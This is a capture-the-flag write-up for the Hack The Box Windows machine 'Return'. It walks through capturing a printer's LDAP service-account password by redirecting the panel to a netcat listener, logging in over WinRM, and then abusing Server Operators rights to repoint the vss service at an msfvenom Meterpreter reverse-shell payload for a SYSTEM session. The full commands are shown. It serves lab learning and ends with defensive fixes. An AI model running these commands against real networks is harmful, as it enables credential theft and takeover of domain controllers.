---
title: "Return"
date: 2025-11-21
tags: [windows, active-directory, ldap, privesc, server-operators]
difficulty: easy
platform: HTB
description: "LDAP credential capture from a printer web panel, followed by Server Operators privilege escalation via service binary path modification."
summary: "A printer panel gives up its LDAP password, and Server Operators does the rest"
featured: true
scene: printer
chain: ["Printer panel", "LDAP creds", "Server Operators", "Service path", "SYSTEM"]
---

## Overview

| Field | Details |
|---|---|
| **Machine** | Return |
| **OS** | Windows |
| **Difficulty** | Easy |
| **Status** | Retired |

## TL;DR

- Port 80 hosts a printer admin panel. Its settings page lets me choose which LDAP server the printer logs in to
- I point it at my own machine and catch the password of `svc-printer` in plain text with netcat
- `svc-printer` is allowed in over WinRM and is a member of Server Operators
- That group can change services, so I let the Volume Shadow Copy service start my payload as SYSTEM

## Tools Used

nmapfullscan, enum4linux, netcat, evil-winrm, msfvenom, Metasploit (multi/handler)

---

## Recon

I started with my own wrapper around Nmap, [nmapfullscan](https://github.com/Certifa/nmapfullscan), which scans all TCP ports first and the most common UDP ports after that.

```
Nmap scan report for 10.129.102.16
Host is up (0.012s latency).

PORT      STATE SERVICE       VERSION
53/tcp    open  domain        Simple DNS Plus
80/tcp    open  http          Microsoft IIS httpd 10.0
|_http-server-header: Microsoft-IIS/10.0
| http-methods:
|_  Potentially risky methods: TRACE
|_http-title: HTB Printer Admin Panel
88/tcp    open  kerberos-sec  Microsoft Windows Kerberos (server time: 2025-10-04 16:58:44Z)
135/tcp   open  msrpc         Microsoft Windows RPC
139/tcp   open  netbios-ssn   Microsoft Windows netbios-ssn
389/tcp   open  ldap          Microsoft Windows Active Directory LDAP (Domain: return.local0., Site: Default-First-Site-Name)
445/tcp   open  microsoft-ds?
464/tcp   open  kpasswd5?
593/tcp   open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
636/tcp   open  tcpwrapped
3268/tcp  open  ldap          Microsoft Windows Active Directory LDAP (Domain: return.local0., Site: Default-First-Site-Name)
3269/tcp  open  tcpwrapped
5985/tcp  open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
9389/tcp  open  mc-nmf        .NET Message Framing
47001/tcp open  http          Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-title: Not Found
|_http-server-header: Microsoft-HTTPAPI/2.0
49664/tcp open  msrpc         Microsoft Windows RPC
49665/tcp open  msrpc         Microsoft Windows RPC
49666/tcp open  msrpc         Microsoft Windows RPC
49667/tcp open  msrpc         Microsoft Windows RPC
49671/tcp open  msrpc         Microsoft Windows RPC
49674/tcp open  ncacn_http    Microsoft Windows RPC over HTTP 1.0
49675/tcp open  msrpc         Microsoft Windows RPC
49677/tcp open  msrpc         Microsoft Windows RPC
49680/tcp open  msrpc         Microsoft Windows RPC
49697/tcp open  msrpc         Microsoft Windows RPC
Service Info: Host: PRINTER; OS: Windows; CPE: cpe:/o:microsoft:windows

Host script results:
| smb2-security-mode:
|   3:1:1:
|_    Message signing enabled and required
|_clock-skew: 18m34s
| smb2-time:
|   date: 2025-10-04T16:59:42
|_  start_date: N/A
```

UDP added nothing new, only DNS, Kerberos and NTP answered.

Kerberos, LDAP and the global catalog on 3268 together mean this is a domain controller, for the domain `return.local`. Two other ports stood out to me. Port 80 has a page called "HTB Printer Admin Panel", which is a strange thing to find on a domain controller. Port 5985 is WinRM, so if I find a password for the right account, I have a shell.

---

## Enumeration

### SMB gives a name and nothing more

Before opening the website I ran `enum4linux` to see what the machine says without a password.

```bash
enum4linux -a 10.129.102.16
```

```
Domain Name: RETURN
Domain Sid: S-1-5-21-3750359090-2939318659-876128439

[+] Host is part of a domain (not a workgroup)
```

![enum4linux output](/images/writeups/return/enum4linux-1.png)

This confirmed the domain, but it gave me no way in. I moved on to the website.

### The printer panel

The home page is only a picture of a printer, with nothing to click on.

![Home page of the HTB Printer Admin Panel, showing only a drawing of a printer](/images/writeups/return/printerhomepage-2.png)

The Settings page is a different story.

![Settings page with server address printer.return.local, port 389, username svc-printer and a masked password](/images/writeups/return/printersettings-3.png)

It shows a server address, port `389`, the username `svc-printer` and a password hidden behind asterisks. Port 389 is LDAP. Office printers often keep an account like this so they can look up users in Active Directory, for example to fill the address book.

What caught my eye is that I can edit the server address. The panel logs in to whatever server is in that field, and nobody asked me to log in first. So I don't need to see the password. I only need the printer to send it to me.

---

## Foothold: let the printer send its password

### Why this works

With a simple LDAP bind, the client sends its username and password to the server as they are. On port 389 there is no encryption around it unless the client asks for that. The printer also has no way to notice that the server on the other side has changed. Whoever answers on port 389 gets the password.

### Catch the login with netcat

I started a listener on the LDAP port. It needs `sudo`, because ports below 1024 are reserved for root.

```bash
sudo nc -lvnp 389
```

Then I changed Server Address to my `tun0` address and clicked **Update**. The printer connected to me:

```
Listening on 0.0.0.0 389
Connection received on 10.129.102.16 60017
0*`%return\svc-printer
                       1edFg43012!!
```

![netcat capturing LDAP credentials](/images/writeups/return/nc-4.png)

The odd characters are the LDAP message around it. Netcat doesn't understand LDAP and prints everything as text, but the username and the password are easy to read: `return\svc-printer` with `1edFg43012!!`.

### Log in over WinRM

Port 5985 was open, so that was the first place to try the password.

```bash
evil-winrm -i 10.129.102.16 -u svc-printer -p '1edFg43012!!'
```

```
Info: Establishing connection to remote endpoint
*Evil-WinRM* PS C:\Users\svc-printer\Documents>
```

![Evil-WinRM shell established](/images/writeups/return/evilwinrm-5.png)

`user.txt` is on the desktop of `svc-printer`.

![User flag](/images/writeups/return/userflag-6.png)

---

## Privilege Escalation: Server Operators

### What this account is allowed to do

A service account often has more rights than it needs, so I looked at its groups first.

```powershell
net user svc-printer
```

```
User name                    svc-printer
Full Name                    SVCPrinter
Comment                      Service Account for Printer
User's comment
Country/region code          000 (System Default)
Account active               Yes
Account expires              Never

Password last set            5/26/2021 1:15:13 AM
Password expires             Never
Password changeable          5/27/2021 1:15:13 AM
Password required            Yes
User may change password     Yes

Workstations allowed         All
Logon script
User profile
Home directory
Last logon                   10/4/2025 10:35:27 AM

Logon hours allowed          All

Local Group Memberships      *Print Operators      *Remote Management Use
                             *Server Operators
Global Group memberships     *Domain Users
The command completed successfully.
```

![net user output showing Server Operators group](/images/writeups/return/show-net-user-7.png)

Remote Management Users explains why WinRM let me in. **Server Operators** is the group that matters. It exists only on domain controllers, and its members can stop and start services there.

### Why a service leads to SYSTEM

A Windows service is a program with a few settings around it: which file to start, and under which account. The Volume Shadow Copy service, `vss`, runs as LocalSystem. If I can change the file it starts, Windows runs my file with those rights. I don't have to break anything. The group membership allows it.

### Build and upload the payload

I made a Meterpreter executable that connects back to me.

```bash
msfvenom -p windows/meterpreter/reverse_tcp LHOST=tun0 LPORT=4444 -f exe > shell-x86.exe
```

```
[-] No platform was selected, choosing Msf::Module::Platform::Windows from the payload
[-] No arch selected, selecting arch: x86 from the payload
No encoder specified, outputting raw payload
Payload size: 354 bytes
Final size of exe file: 73802 bytes
```

![msfvenom generating payload](/images/writeups/return/msfvenom-8.png)

Evil-WinRM can upload files itself, so I used the session I already had.

```powershell
upload /home/certifa/Desktop/htb/htb-boxes/Target/shell-x86.exe
```

```
Info: Uploading /home/certifa/Desktop/htb/htb-boxes/Target/shell-x86.exe to C:\Users\svc-printer\Documents\shell-x86.exe

Data: 98400 bytes of 98400 bytes copied

Info: Upload successful!
```

![shell uploaded](/images/writeups/return/shell-9.png)

On my side, Metasploit waits for the connection:

```bash
msfconsole -q
use exploit/multi/handler
set PAYLOAD windows/meterpreter/reverse_tcp
set LHOST tun0
set LPORT 4444
run
```

![Metasploit multi/handler configured](/images/writeups/return/multiculti-10.png)

![The handler running and waiting on port 4444](/images/writeups/return/11.png)

### Point the service at my file

```powershell
sc.exe config vss binPath="C:\Users\svc-printer\Documents\shell-x86.exe"
```

```
[SC] ChangeServiceConfig SUCCESS
```

![sc.exe modifying service path](/images/writeups/return/sc.exec-12.png)

The `.exe` in `sc.exe` is needed. In Windows PowerShell, `sc` on its own is short for `Set-Content`, which writes to a file and has nothing to do with services.

The new path only counts from the next start, so I stopped the service and started it again.

```powershell
sc.exe stop vss
sc.exe start vss
```

```
[*] Started reverse TCP handler on 10.10.14.242:4444
[*] Sending stage (177734 bytes) to 10.129.102.16
[*] Meterpreter session 1 opened (10.10.14.242:4444 -> 10.129.102.16:52335) at 2025-10-04 17:43:46 +0000
```

![Meterpreter session established](/images/writeups/return/meterpreter-13.png)

### Move out of the service before it dies

My payload is a normal program and not a real service. When Windows starts a service, it expects that program to report back, by default within 30 seconds. Mine never does, so Windows sees a failed start and ends the process, and my shell goes with it.

My own screenshots point the same way. The connection above is session 1, but the session I finished the box with is number 2. I didn't write down how I lost the first one, but this timeout is the most likely reason.

The fix is to move Meterpreter into a process that stays alive. In the output of `ps` I picked an `svchost.exe` that runs as SYSTEM.

```
 4804  628   svchost.exe        x64   0        NT AUTHORITY\LOCAL SERVICE   C:\Windows\System32\svchost.exe
 4924  628   svchost.exe        x64   0        NT AUTHORITY\SYSTEM          C:\Windows\System32\svchost.exe

(Meterpreter 2)(C:\Windows\system32) > migrate 4924
[*] Migrating from 1276 to 4924...
[*] Migration completed successfully.
(Meterpreter 2)(C:\Windows\system32) > shell
Process 1988 created.
Channel 1 created.
Microsoft Windows [Version 10.0.17763.107]
(c) 2018 Microsoft Corporation. All rights reserved.

C:\Windows\system32>whoami
nt authority\system
```

![NT AUTHORITY\SYSTEM](/images/writeups/return/nt-auth-14.png)

The migration is not what gave me SYSTEM. The service already ran with those rights. Moving only keeps the shell alive. `root.txt` is on the desktop of Administrator.

![Root flag](/images/writeups/return/root.png)

![Pwned](/images/writeups/return/pwned.png)

---

## Lessons Learned

- **A masked password is still a password in use.** If I can choose where a device logs in, I can receive what it sends. The same idea applies to scanners, backup tools and anything else with an LDAP settings page.
- **Check the groups of a service account first.** One `net user` showed both how I got in and how I would get to SYSTEM.
- **A payload started as a service has little time.** Migrate straight away, or build it with `-f exe-service` so it answers Windows like a real service.
- **Put the service back.** On a real assignment I would save the original path with `sc.exe qc vss` before changing it, and restore it afterwards.

For the owner of this network, three changes would have stopped me. Put a login on the printer panel. Use LDAPS and check the certificate, so the printer refuses an unknown server. And take `svc-printer` out of Server Operators and Remote Management Users, because looking up names needs neither.

## References

- [LDAP simple authentication (RFC 4513)](https://www.rfc-editor.org/rfc/rfc4513)
- [Active Directory security groups, Server Operators](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/understand-security-groups)
- [How a service has to report to Windows](https://learn.microsoft.com/en-us/windows/win32/services/service-entry-point)
